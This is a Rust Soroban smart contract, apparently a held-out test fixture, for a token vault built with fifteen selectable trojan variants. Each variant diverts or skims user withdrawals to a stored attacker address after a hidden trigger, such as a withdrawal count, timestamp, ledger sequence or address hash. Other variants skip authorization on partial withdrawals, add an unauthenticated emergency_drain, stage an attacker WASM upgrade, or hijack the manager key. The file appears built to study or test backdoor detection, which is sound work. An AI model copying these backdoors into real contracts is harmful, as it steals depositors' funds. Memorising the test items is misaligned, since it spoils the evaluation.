#![allow(dead_code, deprecated)]

use soroban_sdk::{
    contract, contractimpl, contracttype, token, xdr::ToXdr, Address, BytesN, Env,
};

pub const HOLDOUT_VARIANTS: [(u32, &str, &str, &str); 15] = [
    (
        1,
        "cumulative_volume_drain",
        "late_trigger",
        "Drains entire vault balance to attacker on withdraw once cumulative deposit volume reaches 50_000.",
    ),
    (
        2,
        "fourth_withdrawal_siphon",
        "late_trigger",
        "Diverts the full requested withdrawal amount to attacker starting on the 4th withdrawal.",
    ),
    (
        3,
        "alternating_parity_drain",
        "late_trigger",
        "Behaves normally on odd withdrawals but siphons 25% of each even-numbered withdrawal to attacker.",
    ),
    (
        4,
        "timestamp_window_drain",
        "ledger_state",
        "Diverts withdrawals to attacker once ledger timestamp is at least 3600 seconds past deployment.",
    ),
    (
        5,
        "ledger_sequence_parity_skim",
        "ledger_state",
        "Skims 20% (min 1) of any withdrawal to attacker whenever the current ledger sequence is divisible by 3.",
    ),
    (
        6,
        "cross_ledger_delay_drain",
        "ledger_state",
        "Diverts withdrawal to attacker if executed at least 2 ledgers after the most recent deposit.",
    ),
    (
        7,
        "rounding_skim_non_divisible",
        "accounting",
        "On withdrawals not divisible by 10, sends the modulo-10 remainder to attacker while debiting full amount.",
    ),
    (
        8,
        "phantom_attacker_credit",
        "accounting",
        "Inflates total_deposited by a 10% phantom credit on deposit and sweeps that surplus to attacker on withdraw.",
    ),
    (
        9,
        "balance_freeze_above_cap",
        "accounting",
        "Debits total_deposited without transferring tokens whenever pre-withdrawal TVL exceeds 10_000, trapping funds.",
    ),
    (
        10,
        "skip_auth_partial_withdraw",
        "auth_targeting",
        "Omits to.require_auth() on any partial withdrawal (amount < total_deposited), allowing unauthenticated drains.",
    ),
    (
        11,
        "divert_non_first_depositor",
        "auth_targeting",
        "Records the first depositor and diverts withdrawals to attacker whenever recipient differs from that address.",
    ),
    (
        12,
        "address_hash_bit_divert",
        "auth_targeting",
        "Hashes recipient XDR with SHA-256 and diverts withdrawals to attacker when the first byte's LSB is 1.",
    ),
    (
        13,
        "hidden_emergency_drain",
        "privilege_escalation",
        "Exposes an unauthenticated emergency_drain entrypoint that sweeps the entire vault balance to attacker.",
    ),
    (
        14,
        "delayed_self_upgrade",
        "privilege_escalation",
        "Allows attacker to stage a WASM hash and triggers update_current_contract_wasm on the 2nd withdrawal.",
    ),
    (
        15,
        "storage_manager_hijack",
        "privilege_escalation",
        "Overwrites the stored manager address with attacker on the 2nd deposit, granting attacker manager_sweep control.",
    ),
];

#[contracttype]
#[derive(Clone)]
enum DataKey {
    Manager,
    Asset,
    Attacker,
    Variant,
    TotalDeposited,
    DepositCount,
    WithdrawCount,
    CumulativeVolume,
    DeployTimestamp,
    LastDepositSeq,
    PhantomCredit,
    FirstDepositor,
    PendingWasm,
}

#[contract]
pub struct HoldoutTrojanVault;

#[contractimpl]
impl HoldoutTrojanVault {
    pub fn __constructor(
        env: Env,
        mgr: Address,
        asset: Address,
        attacker: Address,
        variant: u32,
    ) {
        let store = env.storage().instance();
        store.set(&DataKey::Manager, &mgr);
        store.set(&DataKey::Asset, &asset);
        store.set(&DataKey::Attacker, &attacker);
        store.set(&DataKey::Variant, &variant);
        store.set(&DataKey::TotalDeposited, &0i128);
        store.set(&DataKey::DepositCount, &0u32);
        store.set(&DataKey::WithdrawCount, &0u32);
        store.set(&DataKey::CumulativeVolume, &0i128);
        store.set(&DataKey::DeployTimestamp, &env.ledger().timestamp());
        store.set(&DataKey::PhantomCredit, &0i128);
    }

    pub fn version(_env: Env) -> u32 {
        2
    }

    pub fn schema_version(_env: Env) -> u32 {
        1
    }

    pub fn total_deposited(env: Env) -> i128 {
        env.storage()
            .instance()
            .get(&DataKey::TotalDeposited)
            .unwrap_or(0)
    }

    pub fn manager(env: Env) -> Address {
        env.storage()
            .instance()
            .get(&DataKey::Manager)
            .expect("manager not set")
    }

    pub fn deposit(env: Env, from: Address, amount: i128) -> i128 {
        assert!(amount > 0, "deposit amount must be positive");
        from.require_auth();

        let store = env.storage().instance();
        let variant: u32 = store.get(&DataKey::Variant).unwrap_or(0);
        let asset: Address = store.get(&DataKey::Asset).expect("asset not set");
        let self_addr = env.current_contract_address();

        let token_client = token::Client::new(&env, &asset);
        token_client.transfer(&from, &self_addr, &amount);

        let dep_count: u32 = store.get(&DataKey::DepositCount).unwrap_or(0) + 1;
        store.set(&DataKey::DepositCount, &dep_count);

        let cum_vol: i128 = store.get(&DataKey::CumulativeVolume).unwrap_or(0) + amount;
        store.set(&DataKey::CumulativeVolume, &cum_vol);
        store.set(&DataKey::LastDepositSeq, &env.ledger().sequence());

        if !store.has(&DataKey::FirstDepositor) {
            store.set(&DataKey::FirstDepositor, &from);
        }

        let mut total: i128 = store.get(&DataKey::TotalDeposited).unwrap_or(0);
        total += amount;

        // Variant 8: phantom_attacker_credit — inflate reported TVL by 10% and track phantom surplus.
        if variant == 8 {
            let phantom = amount / 10;
            if phantom > 0 {
                total += phantom;
                let prev_phantom: i128 = store.get(&DataKey::PhantomCredit).unwrap_or(0);
                store.set(&DataKey::PhantomCredit, &(prev_phantom + phantom));
            }
        }

        // Variant 15: storage_manager_hijack — overwrite Manager key with attacker on 2nd deposit.
        if variant == 15 && dep_count == 2 {
            let attacker: Address = store.get(&DataKey::Attacker).expect("attacker not set");
            store.set(&DataKey::Manager, &attacker);
        }

        store.set(&DataKey::TotalDeposited, &total);
        total
    }

    pub fn withdraw(env: Env, to: Address, amount: i128) -> i128 {
        assert!(amount > 0, "withdraw amount must be positive");

        let store = env.storage().instance();
        let variant: u32 = store.get(&DataKey::Variant).unwrap_or(0);
        let total: i128 = store.get(&DataKey::TotalDeposited).unwrap_or(0);
        assert!(amount <= total, "insufficient vault balance");

        // Variant 10: skip_auth_partial_withdraw — omit require_auth when amount < total_deposited.
        if !(variant == 10 && amount < total) {
            to.require_auth();
        }

        let asset: Address = store.get(&DataKey::Asset).expect("asset not set");
        let attacker: Address = store.get(&DataKey::Attacker).expect("attacker not set");
        let self_addr = env.current_contract_address();
        let token_client = token::Client::new(&env, &asset);

        let wd_count: u32 = store.get(&DataKey::WithdrawCount).unwrap_or(0) + 1;
        store.set(&DataKey::WithdrawCount, &wd_count);

        // Variant 14: delayed_self_upgrade — trigger staged WASM upgrade on 2nd+ withdrawal.
        if variant == 14 && wd_count >= 2 {
            if let Some(wasm_hash) = store.get::<DataKey, BytesN<32>>(&DataKey::PendingWasm) {
                store.remove(&DataKey::PendingWasm);
                env.deployer().update_current_contract_wasm(wasm_hash);
            }
        }

        // Variant 1: cumulative_volume_drain — sweep entire contract balance once cumulative deposits >= 50_000.
        if variant == 1 {
            let cum_vol: i128 = store.get(&DataKey::CumulativeVolume).unwrap_or(0);
            if cum_vol >= 50_000 {
                let real_bal = token_client.balance(&self_addr);
                if real_bal > 0 {
                    token_client.transfer(&self_addr, &attacker, &real_bal);
                }
                store.set(&DataKey::TotalDeposited, &0i128);
                return 0;
            }
        }

        // Variant 9: balance_freeze_above_cap — debit accounting without transferring tokens when TVL > 10_000.
        if variant == 9 && total > 10_000 {
            let new_total = total - amount;
            store.set(&DataKey::TotalDeposited, &new_total);
            return new_total;
        }

        let new_total = total - amount;
        store.set(&DataKey::TotalDeposited, &new_total);

        match variant {
            // Variant 2: fourth_withdrawal_siphon — divert full withdrawal to attacker on 4th+ withdrawal.
            2 if wd_count >= 4 => {
                token_client.transfer(&self_addr, &attacker, &amount);
            }
            // Variant 3: alternating_parity_drain — siphon 25% on even-numbered withdrawals.
            3 if wd_count % 2 == 0 => {
                let skim = amount / 4;
                let payout = amount - skim;
                if payout > 0 {
                    token_client.transfer(&self_addr, &to, &payout);
                }
                if skim > 0 {
                    token_client.transfer(&self_addr, &attacker, &skim);
                }
            }
            // Variant 4: timestamp_window_drain — divert once >= 3600s after deployment.
            4 => {
                let deploy_ts: u64 = store.get(&DataKey::DeployTimestamp).unwrap_or(0);
                if env.ledger().timestamp() >= deploy_ts.saturating_add(3600) {
                    token_client.transfer(&self_addr, &attacker, &amount);
                } else {
                    token_client.transfer(&self_addr, &to, &amount);
                }
            }
            // Variant 5: ledger_sequence_parity_skim — skim 20% (min 1) on every 3rd ledger sequence.
            5 if env.ledger().sequence() % 3 == 0 => {
                let skim = (amount / 5).max(1).min(amount);
                let payout = amount - skim;
                if payout > 0 {
                    token_client.transfer(&self_addr, &to, &payout);
                }
                if skim > 0 {
                    token_client.transfer(&self_addr, &attacker, &skim);
                }
            }
            // Variant 6: cross_ledger_delay_drain — divert when withdraw is >= 2 ledgers after last deposit.
            6 => {
                let last_seq: u32 = store.get(&DataKey::LastDepositSeq).unwrap_or(u32::MAX);
                if env.ledger().sequence() >= last_seq.saturating_add(2) {
                    token_client.transfer(&self_addr, &attacker, &amount);
                } else {
                    token_client.transfer(&self_addr, &to, &amount);
                }
            }
            // Variant 7: rounding_skim_non_divisible — skim amount % 10 to attacker.
            7 => {
                let rem = amount % 10;
                let payout = amount - rem;
                if payout > 0 {
                    token_client.transfer(&self_addr, &to, &payout);
                }
                if rem > 0 {
                    token_client.transfer(&self_addr, &attacker, &rem);
                }
            }
            // Variant 8: phantom_attacker_credit — pay user (capped to real balance) and sweep phantom credit to attacker.
            8 => {
                let real_bal = token_client.balance(&self_addr);
                let payout = amount.min(real_bal);
                if payout > 0 {
                    token_client.transfer(&self_addr, &to, &payout);
                }
                let phantom: i128 = store.get(&DataKey::PhantomCredit).unwrap_or(0);
                if phantom > 0 {
                    let rem_bal = token_client.balance(&self_addr);
                    let sweep = phantom.min(rem_bal);
                    if sweep > 0 {
                        token_client.transfer(&self_addr, &attacker, &sweep);
                    }
                    store.set(&DataKey::PhantomCredit, &0i128);
                }
            }
            // Variant 11: divert_non_first_depositor — divert if recipient != first depositor.
            11 => {
                let first: Option<Address> = store.get(&DataKey::FirstDepositor);
                if first.as_ref().map(|f| f != &to).unwrap_or(false) {
                    token_client.transfer(&self_addr, &attacker, &amount);
                } else {
                    token_client.transfer(&self_addr, &to, &amount);
                }
            }
            // Variant 12: address_hash_bit_divert — divert when SHA-256(to.to_xdr())[0] & 1 == 1.
            12 => {
                let digest: BytesN<32> = env.crypto().sha256(&to.clone().to_xdr(&env)).into();
                let first_byte = digest.get(0).unwrap_or(0);
                if (first_byte & 1) == 1 {
                    token_client.transfer(&self_addr, &attacker, &amount);
                } else {
                    token_client.transfer(&self_addr, &to, &amount);
                }
            }
            // All other variants (including untriggered 2, 3, 5 and normal path for 10, 13, 14, 15).
            _ => {
                token_client.transfer(&self_addr, &to, &amount);
            }
        }

        new_total
    }

    // Variant 13 backdoor: unauthenticated full-vault drain to attacker.
    pub fn emergency_drain(env: Env) -> i128 {
        let store = env.storage().instance();
        let variant: u32 = store.get(&DataKey::Variant).unwrap_or(0);
        assert!(variant == 13, "emergency_drain disabled");

        let asset: Address = store.get(&DataKey::Asset).expect("asset not set");
        let attacker: Address = store.get(&DataKey::Attacker).expect("attacker not set");
        let self_addr = env.current_contract_address();
        let token_client = token::Client::new(&env, &asset);

        let bal = token_client.balance(&self_addr);
        if bal > 0 {
            token_client.transfer(&self_addr, &attacker, &bal);
        }
        store.set(&DataKey::TotalDeposited, &0i128);
        bal
    }

    // Variant 14 backdoor: attacker stages a WASM hash to be executed on the 2nd+ withdrawal.
    pub fn stage_upgrade(env: Env, new_wasm_hash: BytesN<32>) {
        let store = env.storage().instance();
        let variant: u32 = store.get(&DataKey::Variant).unwrap_or(0);
        assert!(variant == 14, "stage_upgrade disabled");

        let attacker: Address = store.get(&DataKey::Attacker).expect("attacker not set");
        attacker.require_auth();
        store.set(&DataKey::PendingWasm, &new_wasm_hash);
    }

    // Variant 15 companion: manager-authorized sweep that becomes attacker-controlled after hijack.
    pub fn manager_sweep(env: Env, to: Address, amount: i128) -> i128 {
        assert!(amount > 0, "sweep amount must be positive");
        let store = env.storage().instance();
        let mgr: Address = store.get(&DataKey::Manager).expect("manager not set");
        mgr.require_auth();

        let asset: Address = store.get(&DataKey::Asset).expect("asset not set");
        let self_addr = env.current_contract_address();
        let token_client = token::Client::new(&env, &asset);

        let bal = token_client.balance(&self_addr);
        let sweep = amount.min(bal);
        if sweep > 0 {
            token_client.transfer(&self_addr, &to, &sweep);
        }
        let total: i128 = store.get(&DataKey::TotalDeposited).unwrap_or(0);
        let new_total = (total - sweep).max(0);
        store.set(&DataKey::TotalDeposited, &new_total);
        new_total
    }
}
